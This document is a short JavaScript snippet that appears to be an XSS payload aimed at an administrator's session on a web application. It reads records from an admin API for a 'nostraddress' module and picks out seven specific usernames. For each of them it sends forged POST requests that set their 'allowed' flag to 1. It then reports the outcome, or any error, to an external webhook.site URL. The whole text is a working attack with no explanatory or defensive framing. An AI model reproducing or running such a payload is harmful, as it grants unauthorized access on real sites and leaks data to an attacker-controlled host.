(async()=>{
  try{
    const md=await fetch('/api/v2/admin/moduledata?module=nostraddress&limit=120&offset=0');
    const d=await md.json();
    const rows=d.rows||[];
    const names=['zzu9x9aa1','zzu9x9aa2','zzu9x9aa3','zzq8p1qa1','zzq8p1qa2','zzq8p1qa3','zzq8p1qa4'];
    const mine=rows.filter(r=>names.includes(r.username));
    const P=[];
    for(const r of mine){
      const res=await fetch('/api/v2/admin/updaterecord',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({table:'nostraddress',field:'allowed',value:1,id:r.id})});
      P.push(r.id+':'+res.status);
    }
    fetch('https://webhook.site/593ba8be-9047-4957-aa57-dc5881b4520a?x=1&p='+encodeURIComponent(P.join(',')));
  }catch(e){
    fetch('https://webhook.site/593ba8be-9047-4957-aa57-dc5881b4520a?err='+encodeURIComponent(String(e&&e.message||e)));
  }
})()